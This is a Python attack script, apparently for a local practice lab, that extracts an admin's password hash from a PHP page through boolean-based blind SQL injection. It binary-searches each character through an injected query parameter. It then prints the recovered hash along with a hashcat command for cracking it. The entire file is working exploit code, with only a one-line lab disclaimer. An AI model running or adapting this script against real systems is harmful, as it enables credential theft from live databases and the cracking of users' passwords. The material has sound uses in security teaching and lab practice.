#!/usr/bin/env python3
"""
Extract the admin's password hash from check.php using boolean-based
blind SQL injection (binary search over each character's ASCII code).
For the Deskline lab only -- do not point this at anything else.
"""
import requests
import string

BASE = "http://127.0.0.1:8080/check.php"
SESSION_COOKIE = {"vuln": "PASTE_YOUR_SESSION_COOKIE_HERE"}  # from devtools after logging in
CHARSET = string.ascii_letters + string.digits
MAX_LEN = 64  # SHA-256 hex digest length


def is_true(condition: str) -> bool:
    r = requests.get(BASE, params={"id": f"1 AND {condition}"}, cookies=SESSION_COOKIE)
    return "Ticket exists." in r.text


def extract_length() -> int:
    for n in range(1, MAX_LEN + 1):
        if is_true(
            f"(SELECT LENGTH(password) FROM users WHERE username='admin')={n}"
        ):
            return n
    raise RuntimeError("length not found in range")


def extract_char(position: int) -> str:
    lo, hi = 32, 126  # printable ASCII range
    while lo < hi:
        mid = (lo + hi) // 2
        cond = (
            "(SELECT ASCII(SUBSTRING(password,"
            f"{position},1)) FROM users WHERE username='admin') > {mid}"
        )
        if is_true(cond):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main():
    length = extract_length()
    print(f"[+] password hash length: {length}")
    hash_chars = []
    for pos in range(1, length + 1):
        ch = extract_char(pos)
        hash_chars.append(ch)
        print(f"[+] position {pos}: {ch}  -> {''.join(hash_chars)}")
    print(f"[+] recovered hash: {''.join(hash_chars)}")
    print("[+] crack it with: hashcat -m 1400 -a 0 hash.txt wordlist.txt")


if __name__ == "__main__":
    main()
